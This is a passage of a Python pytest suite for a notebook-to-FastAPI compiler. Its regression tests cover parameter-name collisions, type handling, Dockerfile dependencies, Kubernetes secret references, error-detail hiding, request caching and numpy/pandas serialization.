        env={**os.environ, "NOTEBOOK_API_HASH_LOCK": "0"},
    )
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "Would build Docker image 'cafe2:latest'" in proc.stdout


def test_parameter_named_config_does_not_break_the_generated_app(tmp_path):
    """A field called `Config` made Pydantic raise '"Config" and
    "model_config" cannot be used together' when the generated app was
    imported, so one `def run(Config=None)` took down every endpoint."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def f(a=1, Config=7):\n"
            "    return [a, Config]\n"
            "\n"
            "def g():\n"
            "    return 'ok'\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/f", json={{"Config": 9}}, headers=headers).json() == {{"result": [1, 9]}}
assert client.post("/f", headers=headers).json() == {{"result": [1, 7]}}
assert client.post("/g", headers=headers).json() == {{"result": "ok"}}
assert client.get("/openapi.json").status_code == 200

print("CONFIG_PARAM_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "CONFIG_PARAM_OK" in proc.stdout


def test_function_named_like_another_functions_request_model_keeps_the_app_importable(tmp_path):
    """`t` gets the request model `TRequest`; a notebook function that is
    itself called `TRequest` became an endpoint function of that name,
    rebinding the class so the generated app failed to import."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def TRequest(a=1):\n"
            "    return ['TRequest', a]\n"
            "\n"
            "def t(b=2):\n"
            "    return ['t', b]\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/TRequest", json={{"a": 5}}, headers=headers).json() == {{"result": ["TRequest", 5]}}
assert client.post("/t", json={{"b": 6}}, headers=headers).json() == {{"result": ["t", 6]}}
assert client.get("/openapi.json").status_code == 200

print("MODEL_NAME_COLLISION_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "MODEL_NAME_COLLISION_OK" in proc.stdout


def test_any_annotated_parameter_accepts_a_non_null_value(tmp_path):
    """`typing.Any` is a class on Python 3.11+, so the generated
    `isinstance(value, tp)` check raised "typing.Any cannot be used with
    isinstance()" and every call that actually sent a value for an
    `Any`-annotated parameter answered 500."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import typing\n"
            "from typing import Any\n"
            "\n"
            "def qualified(a: typing.Any = None):\n"
            "    return a\n"
            "\n"
            "def bare(a: Any = None):\n"
            "    return a\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

for route in ("/qualified", "/bare"):
    for value in ([1, 2], {{"k": "v"}}, 5, "s"):
        response = client.post(route, json={{"a": value}}, headers=headers)
        assert response.status_code == 200, (route, value, response.text)
        assert response.json() == {{"result": value}}
    assert client.post(route, headers=headers).json() == {{"result": None}}

print("ANY_PARAM_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ANY_PARAM_OK" in proc.stdout


@pytest.mark.parametrize(
    "module", ["ultralytics", "mediapipe", "deepface", "supervision", "paddleocr", "imgaug"]
)
def test_dockerfile_installs_libgl_for_packages_that_pull_in_opencv(tmp_path, module):
    """These packages depend on the GUI build of OpenCV and import cv2
    themselves, so the image built fine but the first import failed on
    libGL.so.1 -- the failure `import cv2` alone already got apt packages for."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            f"import {module}\n"
            "def add(a: int, b: int) -> int:\n    return a + b\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    dockerfile = (output_dir / "Dockerfile").read_text(encoding="utf-8")
    assert "libgl1" in dockerfile
    assert "libglib2.0-0" in dockerfile
    assert dockerfile.index("apt-get install") < dockerfile.index("pip install")


def test_unserializable_return_value_error_names_the_offending_value(tmp_path):
    """A returned value JSON cannot carry got a 500 whose detail was the
    encoder's internal attempts -- `[TypeError("'builtin_function_or_method'
    object is not iterable"), TypeError('vars() argument must have __dict__
    attribute')]` -- never saying which value or type was at fault."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import threading\n"
            "def top():\n"
            "    return len\n"
            "\n"
            "def nested():\n"
            "    return {'ok': 1, 'items': [1, threading.Lock()]}\n"
            "\n"
            "def fine():\n"
            "    return {'ok': [1, 2]}\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

top = client.post("/top", headers=headers)
assert top.status_code == 500, top.text
assert "result is a 'builtin_function_or_method' object" in top.json()["detail"], top.text
assert "TypeError" not in top.json()["detail"], top.text

nested = client.post("/nested", headers=headers)
assert nested.status_code == 500, nested.text
assert "result['items'][1] is a 'lock' object" in nested.json()["detail"], nested.text

assert client.post("/fine", headers=headers).json() == {{"result": {{"ok": [1, 2]}}}}

print("UNSERIALIZABLE_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNSERIALIZABLE_OK" in proc.stdout


def test_kubernetes_manifest_reads_the_webhook_secret_from_the_secret_not_a_literal(tmp_path):
    """NOTEBOOK_API_WEBHOOK_SECRET was emitted as a plain `value: ""` env
    entry, so the only way to set it was typing the signing secret into a
    manifest that lives in version control. It now comes from the same
    Secret as the API key, optional so an unset key still sends webhooks
    unsigned."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    manifest = (output_dir / "kubernetes.yaml").read_text(encoding="utf-8")
    assert (
        "            - name: NOTEBOOK_API_WEBHOOK_SECRET\n"
        "              valueFrom:\n"
        "                secretKeyRef:\n"
        "                  name: generated-secrets\n"
        "                  key: NOTEBOOK_API_WEBHOOK_SECRET\n"
        "                  optional: true\n"
    ) in manifest
    assert "NOTEBOOK_API_WEBHOOK_SECRET\n              value:" not in manifest


def test_background_task_error_honors_hide_error_details(tmp_path):
    """NOTEBOOK_API_HIDE_ERROR_DETAILS kept exception text out of synchronous
    500s, but a failed background task still stored `str(e)` as the task's
    "error" -- readable via GET /tasks/{id} and sent in the webhook -- so a
    message holding a path or token leaked through the async route."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: background\n"
            "def train():\n"
            "    raise ValueError('cannot open /srv/secret/path.csv')\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import os, sys, time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

task_id = client.post("/train", headers=headers).json()["task_id"]
for _ in range(50):
    task = client.get(f"/tasks/{{task_id}}", headers=headers).json()
    if task["status"] != "processing":
        break
    time.sleep(0.1)

assert task["status"] == "failed", task
if os.environ.get("NOTEBOOK_API_HIDE_ERROR_DETAILS") == "true":
    assert "/srv/secret" not in task["error"], task
else:
    assert "/srv/secret/path.csv" in task["error"], task

print("TASK_ERROR_OK")
"""

    for hide in ("true", "false"):
        proc = subprocess.run(
            [sys.executable, "-c", script],
            cwd=str(workdir),
            capture_output=True,
            text=True,
            timeout=60,
            env={**os.environ, "NOTEBOOK_API_HIDE_ERROR_DETAILS": hide},
        )

        assert proc.returncode == 0, proc.stdout + proc.stderr
        assert "TASK_ERROR_OK" in proc.stdout


def test_dataframe_with_duplicate_column_names_keeps_every_column(tmp_path):
    """to_dict(orient='records') keyed rows by column name, so a frame with two
    columns called "a" (an ordinary concat/merge result) came back with only
    the last one's values -- the other column silently vanished."""

    pytest.importorskip("pandas")

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import pandas as pd\n"
            "def dup():\n"
            "    return pd.DataFrame([[1, 2, 3]], columns=['a', 'a', 'b'])\n"
            "\n"
            "def plain():\n"
            "    return pd.DataFrame({'a': [1, 2], 'b': ['x', None]})\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/dup", headers=headers).json() == {{"result": [{{"a": 1, "a.1": 2, "b": 3}}]}}
assert client.post("/plain", headers=headers).json() == {{"result": [{{"a": 1, "b": "x"}}, {{"a": 2, "b": None}}]}}

print("DUP_COLUMNS_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DUP_COLUMNS_OK" in proc.stdout


def test_unannotated_parameter_with_whole_number_default_accepts_fractions(tmp_path):
    """`def rate(r=0)` was typed as a strict `int` from its default, so the
    perfectly valid call rate(0.25) answered 422 "got a number with a
    fractional part". A whole-number default now accepts int or float, and an
    int still reaches the function as an int."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def rate(r=0):\n"
            "    return [r, type(r).__name__]\n"
            "\n"
            "def name(n='x'):\n"
            "    return n\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/rate", json={{"r": 0.25}}, headers=headers).json() == {{"result": [0.25, "float"]}}
assert client.post("/rate", json={{"r": 3}}, headers=headers).json() == {{"result": [3, "int"]}}
assert client.post("/rate", headers=headers).json() == {{"result": [0, "int"]}}
assert client.post("/rate", json={{"r": "abc"}}, headers=headers).status_code == 422
assert client.post("/name", json={{"n": 5}}, headers=headers).status_code == 422
assert client.get("/openapi.json").status_code == 200

print("NUMERIC_DEFAULT_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "NUMERIC_DEFAULT_OK" in proc.stdout


def test_exception_raised_inside_a_returned_generator_is_reported_as_the_functions_failure(tmp_path):
    """A generator's body runs only when it is consumed, which happened inside
    the JSON-encoding step: an exception from the notebook's own code
    mid-iteration was answered "returned a value that is not JSON-serializable:
    mid-stream", hiding that the function itself had failed."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def failing():\n"
            "    yield 1\n"
            "    raise RuntimeError('mid-stream')\n"
            "\n"
            "def healthy():\n"
            "    yield 1\n"
            "    yield 2\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

failed = client.post("/failing", headers=headers)
assert failed.status_code == 500, failed.text
assert failed.json()["detail"] == "'failing' raised RuntimeError: mid-stream", failed.text

assert client.post("/healthy", headers=headers).json() == {{"result": [1, 2]}}
# a failed call leaves nothing behind that breaks the next one
assert client.post("/failing", headers=headers).status_code == 500
assert client.post("/healthy", headers=headers).json() == {{"result": [1, 2]}}

print("GENERATOR_FAILURE_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "GENERATOR_FAILURE_OK" in proc.stdout


def test_readme_lists_the_environment_variables_the_notebook_reads(tmp_path):
    """compose, .env.example and kubernetes.yaml all named the variables the
    notebook reads, but the README did not -- so a required one (`os.environ[
    "X"]`, no fallback) failed on startup with a bare KeyError and nothing in
    the README said it had to be set."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import os\n"
            "TOKEN = os.environ['MY_API_TOKEN']\n"
            "URL = os.getenv('DB_URL', 'sqlite://')\n"
            "def f():\n"
            "    return 1\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))
    readme = (output_dir / "README.md").read_text(encoding="utf-8")

    assert "## Environment variables the notebook reads" in readme
    assert "- `MY_API_TOKEN` (**required**)" in readme
    assert "- `DB_URL` (optional)" in readme

    plain = tmp_path / "plain.ipynb"
    plain_nb = nbformat.v4.new_notebook()
    plain_nb.cells.append(nbformat.v4.new_code_cell("def f():\n    return 1\n"))
    with open(plain, "w", encoding="utf-8") as f:
        nbformat.write(plain_nb, f)
    compile_notebook(str(plain), str(tmp_path / "plain_out"))
    assert "Environment variables the notebook reads" not in (
        tmp_path / "plain_out" / "README.md"
    ).read_text(encoding="utf-8")


def test_display_used_before_a_later_definition_of_it_still_gets_the_jupyter_stub(tmp_path):
    """Jupyter injects `display` as a builtin, so an early `display(x)` ran
    even though a later cell imports or defines `display` itself. The stub was
    skipped whenever the name was bound *anywhere* in the notebook, so the
    early call raised NameError the moment the compiled app imported its
    runtime module and every endpoint was down."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def early():\n    return 'early'\n\ndisplay(early)\n")
    )
    notebook.cells.append(
        nbformat.v4.new_code_cell("def display(obj):\n    return 'mine'\n")
    )
    notebook.cells.append(
        nbformat.v4.new_code_cell("def late():\n    return display(1)\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/early", headers=headers).json() == {{"result": "early"}}
assert client.post("/late", headers=headers).json() == {{"result": "mine"}}

print("EARLY_DISPLAY_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "EARLY_DISPLAY_OK" in proc.stdout


def test_concurrent_identical_cached_requests_run_the_notebook_function_once(tmp_path):
    """Every request that arrived while the first was still running missed the
    response cache and ran the (slow, cache-worthy) notebook function again:
    20 identical concurrent requests meant 20 executions. They now share one
    in-flight call per cache key, while different keys still run in parallel
    and a failed call does not wedge the key."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import time, threading\n"
            "CALLS = 0\n"
            "RENDEZVOUS = threading.Barrier(2)\n"
            "# notebook-to-api: cache 60\n"
            "def slow(k: int = 0):\n"
            "    global CALLS\n"
            "    if k > 1:\n"
            "        RENDEZVOUS.wait(timeout=30)  # returns only when both keys run at the same time\n"
            "    else:\n"
            "        time.sleep(0.3)\n"
            "    CALLS += 1\n"
            "    return {'k': k}\n"
            "# notebook-to-api: cache 60\n"
            "FLAKY = 0\n"
            "def flaky(k: int = 0):\n"
            "    global FLAKY\n"
            "    FLAKY += 1\n"
            "    if FLAKY % 2 == 1:\n"
            "        raise ValueError('first call fails')\n"
            "    return {'k': k}\n"
            "def calls():\n"
            "    return CALLS\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import asyncio, sys, time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

import httpx
from generated.app import app

headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

async def main():
    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url="http://t", headers=headers) as client:
        same = await asyncio.gather(*[client.post("/slow", json={{"k": 1}}) for _ in range(10)])
        assert all(r.status_code == 200 and r.json() == {{"result": {{"k": 1}}}} for r in same), [r.text for r in same]
        assert sorted(r.headers["x-cache"] for r in same) == ["HIT"] * 9 + ["MISS"]
        assert (await client.post("/calls")).json() == {{"result": 1}}

        # Both calls wait for each other at a barrier: this passes only if they really run
        # concurrently (a serialized pair breaks the barrier), with no timing assumption.
        other = await asyncio.gather(client.post("/slow", json={{"k": 2}}), client.post("/slow", json={{"k": 3}}))
        assert all(r.status_code == 200 for r in other), [r.text for r in other]

        # A failing leader answers its own error and leaves the key usable.
        first = await client.post("/flaky", json={{"k": 1}})
        assert first.status_code == 500, first.text
        second = await client.post("/flaky", json={{"k": 1}})
        assert second.status_code == 200 and second.json() == {{"result": {{"k": 1}}}}, second.text

asyncio.run(main())
print("SINGLE_FLIGHT_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SINGLE_FLIGHT_OK" in proc.stdout


def test_openapi_request_examples_for_required_model_parameters_are_valid_requests(tmp_path):
    """A required parameter typed as a model, dataclass, TypedDict or
    NamedTuple has no literal default, so its request example held `null` --
    invalid, so the body Swagger pre-fills for "Try it out" answered 422. The
    example is now built from the parameter's own JSON schema, and every
    published example must actually succeed when posted."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import dataclasses\n"
            "from typing import TypedDict, NamedTuple, Optional\n"
            "from pydantic import BaseModel\n"
            "class M(BaseModel):\n"
            "    a: int = 1\n"
            "class TD(TypedDict):\n"
            "    k: int\n"
            "class NT(NamedTuple):\n"
            "    a: int\n"
            "    b: str = 'x'\n"
            "@dataclasses.dataclass\n"
            "class DC:\n"
            "    x: int\n"
            "def model(m: M): return m.a\n"
            "def typed(t: TD): return t['k']\n"
            "def named(n: NT): return n.b\n"
            "def data(d: DC): return d.x\n"
            "def plain(a: int = 1, o: Optional[int] = None): return a\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

spec = client.get("/openapi.json").json()
schemas = spec["components"]["schemas"]
checked = []
for path in ("/model", "/typed", "/named", "/data", "/plain"):
    ref = spec["paths"][path]["post"]["requestBody"]["content"]["application/json"]["schema"]["$ref"]
    example = schemas[ref.split("/")[-1]]["example"]
    response = client.post(path, json=example, headers=headers)
    assert response.status_code == 200, (path, example, response.text)
    checked.append(path)
assert len(checked) == 5

print("OPENAPI_EXAMPLES_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OPENAPI_EXAMPLES_OK" in proc.stdout


def test_numpy_structured_array_keeps_its_field_names_in_the_response(tmp_path):
    """A structured array converted through tolist() into bare tuples, so
    [(1, 2.5)] with fields a and b came back as [[1, 2.5]] -- every field name
    silently dropped. Rows (and a single record) now come back as objects."""

    pytest.importorskip("numpy")

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import numpy as np\n"
            "DT = [('a', 'i4'), ('b', 'f8'), ('s', 'U3')]\n"
            "def table():\n"
            "    return np.array([(1, 2.5, 'x'), (2, float('nan'), 'y')], dtype=DT)\n"
            "def record():\n"
            "    return np.array([(1, 2.5, 'x')], dtype=DT)[0]\n"
            "def wrapped():\n"
            "    return {'rows': np.zeros(2, dtype=[('p', 'i4')]), 'n': 3}\n"
            "def plain():\n"
            "    return np.arange(3)\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def result(path):
    response = client.post(path, headers=headers)
    assert response.status_code == 200, response.text
    return response.json()["result"]

assert result("/table") == [{{"a": 1, "b": 2.5, "s": "x"}}, {{"a": 2, "b": None, "s": "y"}}]
assert result("/record") == {{"a": 1, "b": 2.5, "s": "x"}}
assert result("/wrapped") == {{"rows": [{{"p": 0}}, {{"p": 0}}], "n": 3}}
assert result("/plain") == [0, 1, 2]

print("STRUCTURED_ARRAY_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "STRUCTURED_ARRAY_OK" in proc.stdout


def test_numpy_datetime64_nanoseconds_serialize_as_iso_strings_not_integers(tmp_path):
    """datetime64[ns] -- numpy's default unit, and what a pandas column's
    `.values` returns -- converted through tolist() into bare integer
    nanoseconds (1577836800000000000), while coarser units already came back as
    ISO dates: a time column silently turned into huge integers."""

    pytest.importorskip("numpy")

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import numpy as np\n"
            "def ns():\n"
            "    return np.array(['2020-01-01T10:00:00', 'NaT'], dtype='datetime64[ns]')\n"
            "def scalar():\n"
            "    return np.datetime64('2020-01-01T10:00:00', 'ns')\n"
            "def fine():\n"
            "    return np.array(['2020-01-01T00:00:00.000000001'], dtype='datetime64[ns]')\n"
            "def days():\n"
            "    return np.array(['2020-01-01'], dtype='datetime64[D]')\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def result(path):
    response = client.post(path, headers=headers)
    assert response.status_code == 200, response.text
    return response.json()["result"]

assert result("/ns") == ["2020-01-01T10:00:00", None]
assert result("/scalar") == "2020-01-01T10:00:00"
# sub-microsecond precision is kept, not truncated
assert result("/fine") == ["2020-01-01T00:00:00.000000001"]
assert result("/days") == ["2020-01-01"]

print("DATETIME64_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DATETIME64_OK" in proc.stdout


def test_missing_required_environment_variable_fails_startup_with_an_actionable_message(tmp_path):
    """A required os.environ["X"] that is not set raised a bare KeyError from
    the notebook's own code, so the app died at startup with "KeyError: 'X'"
    and nothing saying it was a missing setting. Only a KeyError that really
    came from os.environ is rewritten; an ordinary dict KeyError is untouched."""

    def write(name, source):
        notebook = nbformat.v4.new_notebook()
        notebook.cells.append(nbformat.v4.new_code_cell(source))
        path = tmp_path / f"{name}.ipynb"
        with open(path, "w", encoding="utf-8") as f:
            nbformat.write(notebook, f)
        return path

    env_nb = write(
        "env_nb",
        "import os\nTOKEN = os.environ['NB_STARTUP_TEST_TOKEN']\n\ndef f():\n    return TOKEN\n",
    )
    dict_nb = write(
        "dict_nb",
        "CONFIG = {}\nVALUE = CONFIG['NB_STARTUP_TEST_TOKEN']\n\ndef f():\n    return 1\n",
    )

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import os, sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(env_nb)!r}, "env_app")
compile_notebook({str(dict_nb)!r}, "dict_app")

os.environ.pop("NB_STARTUP_TEST_TOKEN", None)

try:
    import env_app.app
except RuntimeError as exc:
    message = str(exc)
    assert "NB_STARTUP_TEST_TOKEN" in message and "which is not set" in message, message
    assert exc.__cause__ is None
else:
    raise AssertionError("expected the import to fail")

try:
    import dict_app.app
except KeyError:
    pass
else:
    raise AssertionError("an ordinary dict KeyError must propagate unchanged")

for name in [m for m in sys.modules if m.startswith("env_app")]:
    del sys.modules[name]
os.environ["NB_STARTUP_TEST_TOKEN"] = "secret-value"
import env_app.app

print("STARTUP_ENV_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "STARTUP_ENV_OK" in proc.stdout


def test_requirements_leave_out_stdlib_modules_removed_without_a_pypi_backport(tmp_path, capsys):
    """`import spwd` etc. on Python 3.13 wrote a bare `spwd` line, a name that
    does not exist on PyPI, so `pip install -r requirements.txt` failed. Modules
    that do have a backport (`cgi` -> legacy-cgi) are still mapped."""
    from backend.compiler import resolve_requirements, write_requirements

